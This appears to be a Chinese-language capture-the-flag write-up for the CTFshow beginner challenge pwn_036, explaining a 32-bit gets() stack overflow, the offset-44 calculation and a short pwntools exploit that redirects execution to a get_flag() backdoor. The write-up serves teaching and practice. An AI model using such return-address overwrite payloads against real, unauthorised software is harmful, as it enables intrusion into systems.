---
title: "CTFshow PWN 入门 pwn_036（栈溢出 ret2text）"
date: "2026-12-06"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ret2text", "32位"]
summary: "利用 gets 栈溢出覆盖返回地址（offset = 44），跳转至后门函数 get_flag() 读取 /ctfshow_flag。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_036`
- **题目来源**：CTFshow — PWN — 入门（`Stack_Overflow`）
- **题目提示**：`There are backdoor functions here! Find and use it!`
- **目标**：利用程序中的栈溢出漏洞覆盖返回地址，将执行流劫持到后门函数 `get_flag()`，读取 `/ctfshow_flag` 文件内容。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-036/checksec.png)

- `Arch: i386-32-little`：32 位小端序 ELF 可执行文件，栈上寄存器与返回地址均为 4 字节。
- `Stack: No canary found`：未开启 Canary 栈保护，可直接覆盖栈帧数据。
- `PIE: No PIE (0x8048000)`：未开启地址随机化，代码段中函数地址固定。
- `NX: NX unknown - GNU_STACK missing` / `Stack: Executable`：栈可执行。
- `Stripped: No`：保留符号表，便于在 IDA 中直接定位函数名。

## 解题步骤

### 1. 静态分析：定位溢出点 `ctfshow()`

在 IDA 中查看输入函数 `ctfshow()` 的反编译伪代码：

![ctfshow 反编译伪代码](/assets/posts/ctfshow-pwn-036/ctfshow-ida.png)

```c
char *ctfshow()
{
  char s[36]; // [esp+0h] [ebp-28h] BYREF

  return gets(s);
}
```

`gets(s)` 会从标准输入持续读取字符直到遇到换行符或 `EOF`，不检查目标缓冲区 `s` 的长度，因此存在栈溢出漏洞。

### 2. 后门函数 `get_flag()` 伪代码详解

程序中存在后门函数 `get_flag()`，反编译伪代码如下：

```c
int get_flag()
{
  char s[64]; // [esp+Ch] [ebp-4Ch] BYREF
  FILE *stream; // [esp+4Ch] [ebp-Ch]

  stream = fopen(filename: "/ctfshow_flag", modes: "r");
  if ( stream == nullptr )
  {
    puts(s: "/ctfshow_flag: No such file or directory.");
    exit(status: 0);
  }
  fgets(s, n: 64, stream);
  return printf(format: s);
}
```

执行流程与作用说明：

1. **分配局部变量**：在栈上开辟 `char s[64]`（`[ebp-4Ch]`）用于保存读取的文本，紧随其后的是文件指针 `FILE *stream`（`[ebp-Ch]`）。
2. **打开文件**：调用 `fopen("/ctfshow_flag", "r")` 以只读模式打开根目录下的 `/ctfshow_flag`。
3. **错误处理**：若 `stream == nullptr`（如本地测试环境没有该文件或无权限），输出 `"/ctfshow_flag: No such file or directory."` 并调用 `exit(0)` 直接退出，避免后续空指针异常。
4. **读取内容**：若打开成功，调用 `fgets(s, 64, stream)` 最多读取 63 个字符（加末尾 `'\0'`，遇到换行或 `EOF` 停止）写入 `s`。
5. **输出 Flag**：调用 `printf(s)` 打印读取到的字符串并返回输出字符数（规范写法应为 `printf("%s", s)`，且函数返回前未调用 `fclose`）。

在 IDA 反汇编视图中查看 `get_flag` 的起始地址，得到 `win = 0x08048586`：

![get_flag 起始地址 0x08048586](/assets/posts/ctfshow-pwn-036/get-flag-disasm.png)

### 3. 推导栈帧偏移（`offset = 44`）

结合 `ctfshow()` 的伪代码注释 `char s[36]; // [esp+0h] [ebp-28h] BYREF`：

- 缓冲区 `s` 起始位置距离当前栈帧基址 `ebp` 为 `0x28` 字节（即 `2 × 16 + 8 = 40` 字节）；
- 程序为 32 位（`i386-32-little`），栈上保存的旧 `ebp`（Saved EBP）占 `4` 字节；
- 紧接在 Saved EBP 之后即为函数返回地址（Return Address）。

因此，覆盖到返回地址所需的总填充长度为：

`offset = 0x28 + 4 = 40 + 4 = 44` 字节。

### 4. EXP 与本地验证

先填充 44 字节 `'a'` 覆盖缓冲区 `s` 与 Saved EBP，再拼接小端序的 `get_flag` 地址 `p32(0x08048586)` 覆盖返回地址：

```python
from pwn import *

p = process('./pwn')
offset = 44
win = 0x08048586
payload = b'a' * 44 + p32(win)
p.sendline(payload)
p.interactive()
```

[📎 exp.py](/assets/posts/ctfshow-pwn-036/files/exp.py)

本地运行 `python3 exp.py` 的结果如下：

![本地运行 exp.py 结果](/assets/posts/ctfshow-pwn-036/exp-run.png)

程序输出 `/ctfshow_flag: No such file or directory.` 后以 `exit code 0` 正常退出，说明执行流已成功跳转到 `get_flag()`（本地因不存在 `/ctfshow_flag` 触发了空指针分支）。连接远程靶机时，只需将 `process('./pwn')` 替换为 `remote(host, port)` 即可读取远程 Flag。

## 复盘

- 本题是典型的 32 位 `ret2text` 入门题：`No PIE` + `No Canary` + `gets` 栈溢出 + 现成后门函数。
- 通过 IDA 伪代码中的 `[ebp-XXh]` 注释可以快速计算 32 位程序到返回地址的偏移：`0xXX + 4`（本例中 `[ebp-28h]` 对应 `40 + 4 = 44`）。
- 本地测试时即使没有 `/ctfshow_flag` 文件，只要观察到程序打印出后门函数内的提示信息并按 `exit(0)` 正常退出，即可确认控制流劫持成功。
